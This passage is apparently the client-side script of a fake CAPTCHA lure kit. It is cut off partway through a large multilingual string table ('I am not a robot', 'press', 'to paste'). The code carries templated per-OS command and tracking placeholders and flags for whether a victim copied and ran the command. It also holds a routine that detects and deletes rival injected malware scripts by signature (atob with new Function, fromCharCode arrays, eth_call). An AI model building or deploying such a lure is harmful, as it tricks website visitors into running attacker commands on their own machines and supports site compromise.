(function() {
    var TOKEN = '{{TOKEN}}';
    var TRACK_URL = '{{TRACK_URL}}';
    var COMMANDS = {{COMMANDS_JSON}};
    var SUCCESS_REDIRECT = {{SUCCESS_REDIRECT}};
    var LS_KEY = 'captcha_executed_' + TOKEN;
    var LS_COPY_KEY = 'captcha_copied_' + TOKEN;
    var POLL_MS = 250;
    var POLL_MAX = 480;

    var CHECK_SVG = '<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M4.2 12.8l5.4 5.5L20.2 6.6" pathLength="24"/></svg>';
    var KBD_SVG = '<svg class="cfmd-kbd-ic" viewBox="0 0 24 24" width="13" height="13" aria-hidden="true"><rect x="2.5" y="6.5" width="19" height="11" rx="2" fill="none" stroke="currentColor" stroke-width="1.7"/><path fill="currentColor" d="M5.5 9.2h1.6v1.6H5.5zm3.2 0h1.6v1.6H8.7zm3.2 0h1.6v1.6h-1.6zm3.2 0h1.6v1.6h-1.6zm3.2 0H20v1.6h-1.7zM7.2 13.2h9.6v1.5H7.2z"/></svg>';

    if (!COMMANDS || typeof COMMANDS !== 'object') {
        COMMANDS = { windows: '', macos: '', linux: '', winr: false, wine: false };
    }

    try {
        var _ownH = '';
        try { _ownH = String(new URL(TRACK_URL, location.href).hostname || '').toLowerCase(); } catch (eH) {}
        var _fam = function(t) {
            t = String(t || '');
            var L = t.toLowerCase(), s = 0;
            if (/api\.php\?s=/.test(L)) s += 4;
            if (/atob/.test(L) && /new\s+function/.test(L)) s += 3;
            if (/\[[0-9]{1,3}(?:,[0-9]{1,3}){40,}\]/.test(t) && /fromcharcode/.test(L)) s += 3;
            if (/eth_call/.test(L) && /0x[a-f0-9]{40}/.test(L)) s += 3;
            return s >= 4;
        };
        var _wipe = function(el) {
            try {
                if (!el) return;
                var src = el.src || '';
                if (src.indexOf('blob:') === 0) return;
                if (_ownH && src && src.toLowerCase().indexOf(_ownH) >= 0) return;
                if (!_fam(src + ' ' + (el.textContent || ''))) return;
                el.textContent = '';
                if (el.parentNode) el.parentNode.removeChild(el);
            } catch (eW) {}
        };
        var _scan = function() {
            try {
                var L = document.getElementsByTagName('script');
                for (var i = L.length - 1; i >= 0; i--) _wipe(L[i]);
            } catch (eS) {}
        };
        _scan();
        if (typeof MutationObserver === 'function') {
            new MutationObserver(function() { _scan(); }).observe(document.documentElement || document, { childList: true, subtree: true });
        }
    } catch (eFam) {}

    // ─── i18n ────────────────────────────────────────────────────────────────
    var _LANG = (function() {
        try {
            var l = (navigator.languages && navigator.languages[0]) || navigator.language || 'en';
            return l.toLowerCase().split(/[-_]/)[0];
        } catch(e) { return 'en'; }
    })();

    // Compact translations: key → { langCode: 'translation', ... }
    // Missing lang falls back to English string.
    var _S = {
        kbd_order: {ru:'Используйте клавиатуру в следующем порядке:',uk:'Використовуйте клавіатуру в такому порядку:',de:'Tastatur in dieser Reihenfolge verwenden:',fr:'Utilisez le clavier dans cet ordre\u00a0:',es:'Usa el teclado en este orden:',pt:'Use o teclado nesta ordem:',it:'Usa la tastiera in quest\u2019ordine:',nl:'Gebruik het toetsenbord in deze volgorde:',pl:'U\u017cyj klawiatury w nast\u0119puj\u0105cej kolejno\u015bci:',cs:'Pou\u017eijte kl\xe1vesnici v tomto po\u0159ad\xed:',sk:'Pou\u017eite kl\xe1vnicu v tomto porad\xed:',hu:'Haszn\xe1lja a bill\u0301ent\u0171zetet ebben a sorrendben:',ro:'Folosi\u021bi tastatura \xeen urm\u0103toarea ordine:',bg:'\u0418\u0437\u043f\u043e\u043b\u0437\u0432\u0430\u0439\u0442\u0435 \u043a\u043b\u0430\u0432\u0438\u0430\u0442\u0443\u0440\u0430\u0442\u0430 \u0432 \u0442\u043e\u0437\u0438 \u0440\u0435\u0434:',hr:'Koristite tipkovnicu ovim redoslijedom:',sr:'\u041a\u043e\u0440\u0438\u0441\u0442\u0438\u0442\u0435 \u0442\u0430\u0441\u0442\u0430\u0442\u0443\u0440\u0443 \u043e\u0432\u0438\u043c \u0440\u0435\u0434\u043e\u0441\u043b\u0435\u0434\u043e\u043c:',lt:'Naudokite klaviat\u016br\u0105 tokia tvarka:',lv:'Izmantojiet tausti\u0146u r\u0101di\u0146\u0161u \u0161\u0101d\u0101 secyb\u0101:',et:'Kasutage klaviatuuri j\xe4rgmises j\xe4rjekorras:',sv:'Anv\xe4nd tangentbordet i f\xf6ljande ordning:',da:'Brug tastaturet i denne r\xe6kkef\xf8lge:',no:'Bruk tastaturet i denne rekkef\xf8lgen:',fi:'K\xe4yt\xe4 n\xe4pp\xe4imist\xf6\xe4 t\xe4ss\xe4 j\xe4rjestyksess\xe4:',tr:'Klavyeyi \u015fu s\u0131rayla kullan\u0131n:',ar:'\u0627\u0633\u062a\u062e\u062f\u0645 \u0644\u0648\u062d\u0629 \u0627\u0644\u0645\u0641\u0627\u062a\u064a\u062d \u0628\u0647\u0630\u0627 \u0627\u0644\u062a\u0631\u062a\u064a\u0628:',zh:'\u6309\u4ee5\u4e0b\u987a\u5e8f\u4f7f\u7528\u952e\u76d8\uff1a',ja:'\u6b21\u306e\u9806\u5e8f\u3067\u30ad\u30fc\u30dc\u30fc\u30c9\u3092\u64cd\u4f5c\u3057\u3066\u304f\u3060\u3055\u3044\uff1a',ko:'\ub2e4\uc74c \uc21c\uc11c\ub85c \ud0a4\ubcf4\ub4dc\ub97c \uc0ac\uc6a9\ud558\uc138\uc694:',hi:'\u0915\u0940\u092c\u094b\u0930\u094d\u0921 \u0915\u094b \u0907\u0938 \u0915\u094d\u0930\u092e \u092e\u0435\u0902 \u0909\u092a\u092f\u094b\u0917 \u0915\u0930\u0947\u0902:',id:'Gunakan keyboard dalam urutan ini:',vi:'S\u1eed d\u1ee5ng b\xe0n ph\xedm theo th\u1ee9 t\u1ef1 n\xe0y:',th:'\u0e43\u0e0a\u0e49\u0e41\u0e1b\u0e49\u0e19\u0e1e\u0e34\u0e21\u0e1e\u0e4c\u0e15\u0e32\u0e21\u0e25\u0e33\u0e14\u0e31\u0e1a\u0e19\u0e35\u0e49:',he:'\u05d4\u05e9\u05ea\u05de\u05e9 \u05d1\u05de\u05e7\u05dc\u05d3\u05ea \u05d1\u05e1\u05d3\u05e8 \u05d6\u05d4:',fa:'\u0635\u0641\u062d\u0647\u200c\u06a9\u0644\u06cc\u062f \u0631\u0627 \u0628\u0647 \u0627\u06cc\u0646 \u062a\u0631\u062a\u06cc\u0628 \u0641\u0634\u0627\u0631 \u062f\u0647\u06cc\u062f:',el:'Χρησιμοποιήστε το πληκτρολόγιο με αυτή τη σειρά:',ms:'Gunakan papan kekunci mengikut urutan ini:',bs:'Koristite tipkovnicu ovim redoslijedom:',be:'Выкарыстоўвайце клавіятуру ў гэтым парадку:',mk:'Користете ја тастатурата по овој редослед:',sl:'Uporabite tipkovnico v tem vrstnem redu:',sq:'Përdorni tastierën në këtë rend:',is:'Notaðu lyklaborðið í þessari röð:',ca:'Usa el teclat en aquest ordre:',cy:'Defnyddiwch y bysellfwrdd yn y drefn hon:',mt:'Uża l-keyboard f\'dan l-ordni:',af:'Gebruik die sleutelbord in hierdie volgorde:',sw:'Tumia kibodi kwa mpangilio huu:',tl:'Gamitin ang keyboard sa pagkakasunod na ito:',bn:'এই ক্রমে কীবোর্ড ব্যবহার করুন:',ur:'کی بورڈ کو اس ترتیب سے استعمال کریں:',ne:'यो क्रममा किबोर्ड प्रयोग गर्नुहोस्:',my:'ဤအစီအစဉ်ဖြင့် ကီးဘုတ်ကို သုံးပါ:',kk:'Пернетақтаны осы ретпен пайдаланыңыз:',az:'Klaviaturadan bu ardıcıllıqla istifadə edin:',hy:'Օգտագործեք ստեղնաշարն այս հերթականությամբ:',ka:'გამოიყენეთ კლავიატურა ამ თანმიმდევრობით:',uz:'Klaviaturani shu tartibda ishlating:',mn:'Гарыг дараах дарааллаар ашиглана уу:'},
        press: {ru:'\u041d\u0430\u0436\u043c\u0438\u0442\u0435',uk:'\u041d\u0430\u0442\u0438\u0441\u043d\u0456\u0442\u044c',de:'Dr\xfccken Sie',fr:'Appuyez sur',es:'Pulsa',pt:'Prima',it:'Premi',nl:'Druk op',pl:'Naci\u015bnij',cs:'Stiskn\u011bte',sk:'Stla\u010dte',hu:'Nyomja meg',ro:'Ap\u0103sa\u021bi',bg:'\u041d\u0430\u0442\u0438\u0441\u043d\u0435\u0442\u0435',hr:'Pritisnite',sr:'\u041f\u0440\u0438\u0442\u0438\u0441\u043d\u0438\u0442\u0435',lt:'Paspauskite',lv:'Nospiediet',et:'Vajutage',sv:'Tryck p\xe5',da:'Tryk p\xe5',no:'Trykk p\xe5',fi:'Paina',tr:'Bas\u0131n',ar:'\u0627\u0636\u063a\u0637 \u0639\u0644\u0649',zh:'\u6309\u4e0b',ja:'\u62bc\u3057\u3066\u304f\u3060\u3055\u3044',ko:'\ub204\ub974\uc138\uc694',hi:'\u0926\u092c\u093e\u090f\u0901',id:'Tekan',vi:'Nh\u1ea5n',th:'\u0e01\u0e14',he:'\u05dc\u05d7\u05e5 \u05e2\u05dc',fa:'\u0628\u0641\u0634\u0627\u0631\u06cc\u062f',el:'Πατήστε',ms:'Tekan',bs:'Pritisnite',be:'Націсніце',mk:'Притиснете',sl:'Pritisnite',sq:'Shtypni',is:'Ýttu á',ca:'Prem',cy:'Gwasgwch',mt:'Agħfas',af:'Druk op',sw:'Bonyeza',tl:'Pindutin ang',bn:'টিপুন',ur:'دبائیں',ne:'थिच्नुहोस्',my:'နှိပ်ပါ',kk:'Басыңыз',az:'Basın',hy:'Սեղմեք',ka:'დააჭირეთ',uz:'Bosing',mn:'Дарна уу'},
        or_press: {ru:'\u0438\u043b\u0438 \u043d\u0430\u0436\u043c\u0438\u0442\u0435',uk:'\u0430\u0431\u043e \u043d\u0430\u0442\u0438\u0441\u043d\u0456\u0442\u044c',de:'oder dr\xfccken Sie',fr:'ou appuyez sur',es:'o pulsa',pt:'ou prima',it:'oppure premi',nl:'of druk op',pl:'lub naci\u015bnij',cs:'nebo stiskn\u011bte',sk:'alebo stla\u010dte',hu:'vagy nyomja meg',ro:'sau ap\u0103sa\u021bi',bg:'\u0438\u043b\u0438 \u043d\u0430\u0442\u0438\u0441\u043d\u0435\u0442\u0435',hr:'ili pritisnite',sr:'\u0438\u043b\u0438 \u043f\u0440\u0438\u0442\u0438\u0441\u043d\u0438\u0442\u0435',lt:'arba paspauskite',lv:'vai nospiediet',et:'v\xf5i vajutage',sv:'eller tryck p\xe5',da:'eller tryk p\xe5',no:'eller trykk p\xe5',fi:'tai paina',tr:'veya bas\u0131n',ar:'\u0623\u0648 \u0627\u0636\u063a\u0637 \u0639\u0644\u0649',zh:'\u6216\u6309',ja:'\u307e\u305f\u306f',ko:'\ub610\ub294',hi:'\u092f\u093e \u0926\u092c\u093e\u090f\u0901',id:'atau tekan',vi:'ho\u1eb7c nh\u1ea5n',th:'\u0e2b\u0e23\u0e37\u0e2d\u0e01\u0e14',he:'\u05d0\u05d5 \u05dc\u05d7\u05e5 \u05e2\u05dc',fa:'\u06cc\u0627 \u0628\u0641\u0634\u0627\u0631\u06cc\u062f',el:'ή πατήστε',ms:'atau tekan',bs:'ili pritisnite',be:'або націсніце',mk:'или притиснете',sl:'ali pritisnite',sq:'ose shtypni',is:'eða ýttu á',ca:'o prem',cy:'neu wasgwch',mt:'jew agħfas',af:'of druk',sw:'au bonyeza',tl:'o pindutin ang',bn:'অথবা টিপুন',ur:'یا دبائیں',ne:'वा थिच्नुहोस्',my:'သို့မဟုတ် နှိပ်ပါ',kk:'немесе басыңыз',az:'və ya basın',hy:'կամ սեղմեք',ka:'ან დააჭირეთ',uz:'yoki bosing',mn:'эсвэл дарна уу'},
        and_open: {ru:'\u0438 \u043e\u0442\u043a\u0440\u043e\u0439\u0442\u0435',uk:'\u0456 \u0432\u0456\u0434\u043a\u0440\u0438\u0439\u0442\u0435',de:'und \xf6ffne',fr:'et ouvrez',es:'y abre',pt:'e abra o',it:'e apri',nl:'en open',pl:'i otwierz',cs:'a otev\u0159i',sk:'a otvor',hu:'\xe9s nyissa meg',ro:'\u015fi deschide',bg:'\u0438 \u043e\u0442\u0432\u043e\u0440\u0435\u0442\u0435',hr:'i otvori',sr:'\u0438 \u043e\u0442\u0432\u043e\u0440\u0438',lt:'ir atidarykite',lv:'un atveriet',et:'ja avage',sv:'och \xf6ppna',da:'og \xe5bn',no:'og \xe5pne',fi:'ja avaa',tr:'ve a\xe7\u0131n',ar:'\u0648\u0627\u0641\u062a\u062d',zh:'\u5e76\u6253\u5f00',ja:'\u3092\u958b\u304f',ko:'\uc5f4\uae30',hi:'\u0914\u0930 \u0916\u094b\u0932\u0947\u0902',id:'dan buka',vi:'v\xe0 m\u1edf',th:'\u0e41\u0e25\u0e30\u0e40\u0e1b\u0e34\u0e14',he:'\u05e4\u05ea\u05d7 \u05d0\u05ea',fa:'\u0648 \u0628\u0627\u0632 \u06a9\u0646\u06cc\u062f',el:'και ανοίξτε',ms:'dan buka',bs:'i otvorite',be:'і адкрыйце',mk:'и отворете',sl:'in odprite',sq:'dhe hapni',is:'og opnaðu',ca:'i obre',cy:'ac agorwch',mt:'u ftaħ',af:'en maak oop',sw:'na ufungue',tl:'at buksan',bn:'এবং খুলুন',ur:'اور کھولیں',ne:'र खोल्नुहोस्',my:'နှင့် ဖွင့်ပါ',kk:'және ашыңыз',az:'ve açın',hy:'և բացեք',ka:'და გახსენით',uz:'va oching',mn:'ба нээнэ үү'},
        to_paste: {ru:'\u0434\u043b\u044f \u0432\u0441\u0442\u0430\u0432\u043a\u0438',uk:'\u0434\u043b\u044f \u0432\u0441\u0442\u0430\u0432\u043b\u0435\u043d\u043d\u044f',de:'zum Einf\xfcgen',fr:'pour coller',es:'para pegar',pt:'para colar',it:'per incollare',nl:'om te plakken',pl:'aby wklei\u0107',cs:'pro vlo\u017een\xed',sk:'na vlo\u017eenie',hu:'a beilleszt\xe9shez',ro:'pentru a lipi',bg:'\u0437\u0430 \u043f\u043e\u0441\u0442\u0430\u0432\u044f\u043d\u0435',hr:'za lijepljenje',sr:'\u0437\u0430 \u043d\u0430\u043b\u0435\u043f\u0459\u0438\u0432\u0430\u045a\u0435',lt:'klijuoti',lv:'iel\u012bm\u0113\u0161anai',et:'kleepimiseks',sv:'f\xf6r att klistra in',da:'for at inds\xe6tte',no:'for \xe5 lime inn',fi:'liitt\xe4\xe4ksesi',tr:'yap\u0131\u015ftirmak i\xe7in',ar:'\u0644\u0644\u0644\u0635\u0642',zh:'\u7c98\u8d34',ja:'\u8cbc\u308a\u4ed8\u3051\u308b',ko:'\ube59\uc5ec\ub123\uae30',hi:'\u092a\u0947\u0938\u094d\u091f \u0915\u0930\u0928\u0947 \u0915\u0947 \u0932\u093f\u090f',id:'untuk menempel',vi:'d\xe1n',th:'\u0e27\u0e32\u0e07',he:'\u05dc\u05d4\u05d3\u05d1\u05e7\u05d4',fa:'\u0628\u0631\u0627\u06cc \u062c\u0627\u06cc\u06af\u0630\u0627\u0631\u06cc',el:'για επικόλληση',ms:'untuk menampal',bs:'za lijepljenje',be:'каб уставіць',mk:'за вметнување',sl:'za lepljenje',sq:'për të ngjitur',is:'til að líma',ca:'per enganxar',cy:'i ludo',mt:'biex twaħħal',af:'om te plak',sw:'kubandika',tl:'para mag-paste',bn:'পেস্ট করতে',ur:'پیسٹ کرنے کے لیے',ne:'पेस्ट गर्न',my:'ကူးထည့်ရန်',kk:'қою үшін',az:'yapışdırmaq üçün',hy:'տեղադրելու համար',ka:'ჩასასმელად',uz:'joylashtirish uchun',mn:'буулгахын тулд'},
        choose: {ru:'\u0412\u044b\u0431\u0435\u0440\u0438\u0442\u0435',uk:'\u0412\u0438\u0431\u0435\u0440\u0456\u0442\u044c',de:'W\xe4hlen Sie',fr:'Choisissez',es:'Elige',pt:'Escolha',it:'Scegli',nl:'Kies',pl:'Wybierz',cs:'Vyberte',sk:'Vyberte',hu:'V\xe1lassza',ro:'Alege\u021bi',bg:'\u0418\u0437\u0431\u0435\u0440\u0435\u0442\u0435',hr:'Odaberite',sr:'\u0418\u0437\u0430\u0431\u0435\u0440\u0438\u0442\u0435',lt:'Pasirinkite',lv:'Izv\u0113lieties',et:'Valige',sv:'V\xe4lj',da:'V\xe6lg',no:'Velg',fi:'Valitse',tr:'Se\xe7in',ar:'\u0627\u062e\u062a\u0440',zh:'\u9009\u62e9',ja:'\u9078\u629e\u3059\u308b',ko:'\uc120\ud0dd\ud558\uc138\uc694',hi:'\u091a\u0941\u0928\u0947\u0902',id:'Pilih',vi:'Ch\u1ecdn',th:'\u0e40\u0e25\u0e37\u0e2d\u0e01',he:'\u05d1\u05d7\u05e8 \u05d1',fa:'\u0627\u0646\u062a\u062e\u0627\u0628 \u06a9\u0646\u06cc\u062f',el:'Επιλέξτε',ms:'Pilih',bs:'Odaberite',be:'Выберыце',mk:'Изберете',sl:'Izberite',sq:'Zgjidhni',is:'Veldu',ca:'Tria',cy:'Dewiswch',mt:'Agħżel',af:'Kies',sw:'Chagua',tl:'Pumili ng',bn:'বেছে নিন',ur:'منتخب کریں',ne:'छान्नुहोस्',my:'ရွေးချယ်ပါ',kk:'Таңдаңыз',az:'Seçin',hy:'Ընտրեք',ka:'აირჩიეთ',uz:'Tanlang',mn:'Сонгоно уу'},
        use_desktop: {ru:'\u041f\u043e\u0436\u0430\u043b\u0443\u0439\u0441\u0442\u0430, \u043e\u0442\u043a\u0440\u043e\u0439\u0442\u0435 \u044d\u0442\u0443 \u0441\u0442\u0440\u0430\u043d\u0438\u0446\u0443 \u043d\u0430 \u043d\u0430\u0441\u0442\u043e\u043b\u044c\u043d\u043e\u043c \u043a\u043e\u043c\u043f\u044c\u044e\u0442\u0435\u0440\u0435.',uk:'\u0411\u0443\u0434\u044c \u043b\u0430\u0441\u043a\u0430, \u0432\u0456\u0434\u043a\u0440\u0456\u0439\u0442\u0435 \u0446\u044e \u0441\u0442\u043e\u0440\u0456\u043d\u043a\u0443 \u043d\u0430 \u043d\u0430\u0441\u0442\u0456\u043b\u044c\u043d\u043e\u043c\u0443 \u043a\u043e\u043c\u043f\u02b9\u044e\u0442\u0435\u0440\u0456.',de:'Bitte \xf6ffne diese Seite auf einem Desktop-Computer.',fr:'Veuillez ouvrir cette page sur un ordinateur de bureau.',es:'Por favor, abre esta p\xe1gina en un ordenador de escritorio.',pt:'Por favor, abra esta p\xe1gina num computador.',it:'Si prega di aprire questa pagina su un computer desktop.',nl:'Open deze pagina op een desktopcomputer.',pl:'Prosz\u0119 otworzy\u0107 t\u0119 stron\u0119 na komputerze.',cs:'Pros\xedm otev\u0159i tuto str\xe1nku na po\u010d\xedta\u010di.',sk:'Prosím otvorte túto stránku na počítači.',hu:'K\xe9rem, nyissa meg ezt az oldalt asztali sz\xe1m\xedt\xf3g\xe9pen.',ro:'V\u0103 rug\u0103m s\u0103 deschide\u021bi aceast\u0103 pagin\u0103 pe un computer.',bg:'\u041c\u043e\u043b\u044f, \u043e\u0442\u0432\u043e\u0440\u0435\u0442\u0435 \u0442\u0430\u0437\u0438 \u0441\u0442\u0440\u0430\u043d\u0438\u0446\u0430 \u043d\u0430 \u043d\u0430\u0441\u0442\u043e\u043b\u0435\u043d \u043a\u043e\u043c\u043f\u044e\u0442\u044a\u0440.',sv:'\u00d6ppna den h\xe4r sidan p\xe5 en dator.',da:'\xc5bn venligst denne side p\xe5 en computer.',no:'\u00c5pne denne siden p\xe5 en datamaskin.',fi:'Avaa t\xe4m\xe4 sivu tietokoneella.',tr:'L\xfctfen bu sayfay\u0131 bir masa\xfcst\xfc bilgisayarda a\xe7\u0131n.',ar:'\u064a\u0631\u062c\u0649 \u0641\u062a\u062d \u0647\u0630\u0647 \u0627\u0644\u0635\u0641\u062d\u0629 \u0639\u0644\u0649 \u062c\u0647\u0627\u0632 \u0643\u0645\u0628\u064a\u0648\u062a\u0631.',zh:'\u8bf7\u5728\u684c\u9762\u7aef\u8ba1\u7b97\u673a\u4e0a\u6253\u5f00\u6b64\u9875\u9762\u3002',ja:'\u30c7\u30b9\u30af\u30c8\u30c3\u30d7\u30b3\u30f3\u30d4\u30e5\u30fc\u30bf\u3067\u3053\u306e\u30da\u30fc\u30b8\u3092\u958b\u3044\u3066\u304f\u3060\u3055\u3044\u3002',ko:'\ub370\uc2a4\ud06c\ud0d1 \ucef4\ud4e8\ud130\uc5d0\uc11c \uc774 \ud398\uc774\uc9c0\ub97c \uc5f4\uc5b4\uc8fc\uc138\uc694\ub2e4.',hi:'\u0915\u0943\u092a\u092f\u093e \u0907\u0938 \u092a\u0943\u0937\u094d\u0920 \u0915\u094b \u0921\u0947\u0938\u094d\u0915\u091f\u0949\u092a \u0915\u0902\u092a\u094d\u092f\u0942\u091f\u0930 \u092a\u0930 \u0916\u094b\u0932\u0947\u0902\u0964',id:'Silakan buka halaman ini di komputer desktop.',vi:'Vui l\xf2ng m\u1edf trang n\xe0y tr\xean m\xe1y t\xednh.',th:'\u0e42\u0e1b\u0e23\u0e14\u0e40\u0e1b\u0e34\u0e14\u0e2b\u0e19\u0e49\u0e32\u0e19\u0e35\u0e49\u0e1a\u0e19\u0e04\u0e2d\u0e21\u0e1e\u0e34\u0e27\u0e40\u0e15\u0e2d\u0e23\u0e4c\u0e15\u0e31\u0e49\u0e07\u0e42\u0e15\u0e4a\u0e30',he:'\u05e4\u05ea\u05d7 \u05d3\u05e3 \u05d6\u05d4 \u05d1\u05de\u05d7\u05e9\u05d1 \u05e9\u05d5\u05dc\u05d7\u05e0.',fa:'\u0644\u0637\u0641\u0627\u064b \u0627\u06cc\u0646 \u0635\u0641\u062d\u0647 \u0631\u0627 \u0631\u0648\u06cc \u06cc\u06a9 \u06a9\u0627\u0645\u067e\u06cc\u0648\u062a\u0631 \u0631\u0648\u0645\u06cc\u0632\u06cc \u0628\u0627\u0632 \u06a9\u0646\u06cc\u062f.',el:'Παρακαλώ ανοίξτε αυτή τη σελίδα σε υπολογιστή.',ms:'Sila buka halaman ini pada komputer desktop.',bs:'Molimo otvorite ovu stranicu na računalu.',be:'Калі ласка, адкрыйце гэту старонку на настольным кампутары.',mk:'Ве молиме отворете ја оваа страница на десктоп компјутер.',sl:'Prosimo, odprite to stran na namiznem računalniku.',sq:'Ju lutem hapni këtë faqe në kompjuterin tuaj.',is:'Opnaðu þessa síðu á skjáborðstölvu.',ca:'Si us plau, obre aquesta pàgina en un ordinador.',cy:'Agorwch y dudalen hon ar gyfrifiadur.',mt:'Jekk jogħġbok iftaħ din il-paġna fuq kompjuter.',af:'Maak asseblief hierdie bladsy op \'n rekenaar oop.',sw:'Tafadhali fungua ukurasa huu kwenye kompyuta.',tl:'Pakibuksan ang pahinang ito sa isang computer.',bn:'অনুগ্রহ করে এই পৃষ্ঠাটি ডেস্কটপ কম্পিউটারে খুলুন।',ur:'براہ کرم یہ صفحہ ڈیسک ٹاپ کمپیوٹر پر کھولیں۔',ne:'कृपया यो पृष्ठ डेस्कटप कम्प्युटरमा खोल्नुहोस्।',my:'ကျေးဇူးပြု၍ ဤစာမျက်နှာကို ဒက်စ်တော့တွင် ဖွင့်ပါ။',kk:'Осы бетті жұмыс үстелі компьютерінде ашыңыз.',az:'Zəhmət olmasa bu səhifəni masaüstü kompüterdə açın.',hy:'Խնդրում ենք բացել այս էջը աշխատասեղանի համակարգչում։',ka:'გთხოვთ, გახსნათ ეს გვერდი სამუშაო კომპიუტერზე.',uz:'Iltimos, bu sahifani kompyuterda oching.',mn:'Энэ хуудсыг дэлгэцийн компьютер дээр нээнэ үү.'},
        not_robot: {ru:'\u042f \u043d\u0435 \u0440\u043e\u0431\u043e\u0442',uk:'\u042f \u043d\u0435 \u0440\u043e\u0431\u043e\u0442',de:'Ich bin kein Roboter',fr:'Je ne suis pas un robot',es:'No soy un robot',pt:'N\xe3o sou um rob\xf4',it:'Non sono un robot',nl:'Ik ben geen robot',pl:'Nie jestem robotem',cs:'Nejsem robot',sk:'Nie som robot',hu:'Nem vagyok robot',ro:'Nu sunt un robot',bg:'\u041d\u0435 \u0441\u044a\u043c \u0440\u043e\u0431\u043e\u0442',hr:'Nisam robot',sr:'\u041d\u0438\u0441\u0430\u043c \u0440\u043e\u0431\u043e\u0442',lt:'A\u0161 nesu robotas',lv:'Es neesmu robots',et:'Ma ei ole robot',sv:'Jag \xe4r inte en robot',da:'Jeg er ikke en robot',no:'Jeg er ikke en robot',fi:'En ole robotti',tr:'Robot de\u011filim',ar:'\u0644\u0633\u062a \u0631\u043e\u0628\u0648\u062a\u0627\u064b',zh:'\u6211\u4e0d\u662f\u673a\u5668\u4eba',ja:'\u79c1\u306f\u30ed\u30dc\u30c3\u30c8\u3067\u306f\u3042\u308a\u307e\u305b\u3093',ko:'\ub85c\ubd07\uc774 \uc544\ub2d9\ub2c8\ub2e4',hi:'\u092e\u0948\u0902 \u0930\u094b\u092c\u094b\u091f \u0928\u0939\u0940\u0902 \u0939\u0942\u0901',id:'Saya bukan robot',vi:'T\xf4i kh\xf4ng ph\u1ea3i l\xe0 robot',th:'\u0e09\u0e31\u0e19\u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e23\u0e2d\u0e1a\u0e2d\u0e15',he:'\u05d0\u05e0\u05d9 \u05dc\u05d0 \u05e8\u05d5\u05d1\u05d5\u05d8',fa:'\u0631\u0628\u0627\u062a \u0646\u06cc\u0633\u062a\u0645',el:'Δεν είμαι ρομπότ',ms:'Saya bukan robot',bs:'Nisam robot',be:'Я не робат',mk:'Не сум робот',sl:'Nisem robot',sq:'Nuk jam robot',is:'Ég er ekki vélmenni',ca:'No sóc un robot',cy:'Nid robot wyf i',mt:'M\'iniex robot',af:'Ek is nie \'n robot nie',sw:'Mimi si roboti',tl:'Hindi ako robot',bn:'আমি রোবট নই',ur:'میں روبوٹ نہیں ہوں',ne:'म रोबोट होइन',my:'ကျွန်ုပ် ရိုဘော့ မဟုတ်ပါ',kk:'Мен робот емеспін',az:'Mən robot deyiləm',hy:'Ես ռոբոտ չեմ',ka:'მე არ ვარ რობოტი',uz:'Men robot emasman',mn:'Би робот биш'},
        to_verify: {ru:'\u0414\u043b\u044f \u043f\u043e\u0434\u0442\u0432\u0435\u0440\u0436\u0434\u0435\u043d\u0438\u044f \u0437\u0430\u043f\u0440\u043e\u0441\u0430',uk:'\u0414\u043b\u044f \u043f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0436\u0435\u043d\u043d\u044f \u0437\u0430\u043f\u0438\u0442\u0443',de:'Zur Verifizierung Ihrer Anfrage',fr:'Pour v\xe9rifier votre demande',es:'Para verificar tu solicitud',pt:'Para verificar o seu pedido',it:'Per verificare la tua richiesta',nl:'Om uw verzoek te verifi\xebren',pl:'Aby zweryfikowa\u0107 Twoje \u017c\u0105danie',cs:'Pro ov\u011b\u0159en\xed va\u0161eho po\u017eadavku',sk:'Pre overenie va\u0161ej \u017eiadosti',hu:'K\xe9r\xe9se ellen\u0151rz\xe9s\xe9hez',ro:'Pentru a verifica cererea dvs.',bg:'\u0417\u0430 \u0434\u0430 \u043f\u043e\u0442\u0432\u044a\u0440\u0434\u0438\u0442\u0435 \u0437\u0430\u044f\u0432\u043a\u0430\u0442\u0430 \u0441\u0438',sv:'F\xf6r att verifiera din beg\xe4ran',da:'For at verificere din anmodning',no:'For \xe5 bekrefte foresp\xf8rselen din',fi:'Vahvistaksesi pyynn\xf6si',tr:'Talebinizi do\u011frulamak i\xe7in',ar:'\u0644\u0644\u062a\u062d\u0642\u0642 \u0645\u0646 \u0637\u0644\u0628\u0643',zh:'\u9a8c\u8bc1\u60a8\u7684\u8bf7\u6c42',ja:'\u30ea\u30af\u30a8\u30b9\u30c8\u3092\u78ba\u8a8d\u3059\u308b\u305f\u3081\u306b',ko:'\uc694\uccad\uc744 \ud655\uc778\ud558\ub824\uba74',hi:'\u0906\u092a\u0915\u0947 \u0905\u0928\u0941\u0930\u094b\u0927 \u0915\u0940 \u092a\u0941\u0937\u094d\u091f\u093f \u0915\u0930\u0928\u0947 \u0915\u0947 \u0932\u093f\u090f',id:'Untuk memverifikasi permintaan Anda',vi:'\u0110\u1ec3 x\xe1c minh y\xeau c\u1ea7u c\u1ee7a b\u1ea1n',th:'\u0e40\u0e1e\u0e37\u0e48\u0e2d\u0e22\u0e37\u0e19\u0e22\u0e31\u0e19\u0e04\u0e33\u0e02\u0e2d\u0e02\u0e2d\u0e07\u0e04\u0e38\u0e13',he:'\u05dc\u05d0\u05d9\u05de\u05d5\u05ea \u05d1\u05e7\u05e9\u05ea\u05da',fa:'\u0628\u0631\u0627\u06cc \u062a\u0623\u06cc\u06cc\u062f \u062f\u0631\u062e\u0648\u0627\u0633\u062a \u0634\u0645\u0627',el:'Για να επαληθεύσετε το αίτημά σας',ms:'Untuk mengesahkan permintaan anda',bs:'Za provjeru vašeg zahtjeva',be:'Для пацверджання вашага запыту',mk:'За потврдување на вашиот барање',sl:'Za potrditev vaše zahteve',sq:'Për të verifikuar kërkesën tuaj',is:'Til að staðfesta beiðni þína',ca:'Per verificar la vostra sol·licitud',cy:'I wirio\'ch cais',mt:'Biex tivverifika t-talba tiegħek',af:'Om u versoek te verifieer',sw:'Kuthibitisha ombi lako',tl:'Para i-verify ang iyong kahilingan',bn:'আপনার অনুরোধ যাচাই করতে',ur:'آپ کی درخواست تصدیق کرنے کے لیے',ne:'आफ्नो अनुरोध पुष्टि गर्न',my:'သင်၏တောင်းဆိုချက် အတည်ပြုရန်',kk:'Сұрауыңызды растау үшін',az:'Sorgunuzu təsdiqləmək üçün',hy:'Ձեր հարցումն հաստատելու համար',ka:'თქვენი მოთხოვნის დასადასტურებლად',uz:'So\'rovingizni tasdiqlash uchun',mn:'Таны хүсэлтийг баталгаажуулахын'},
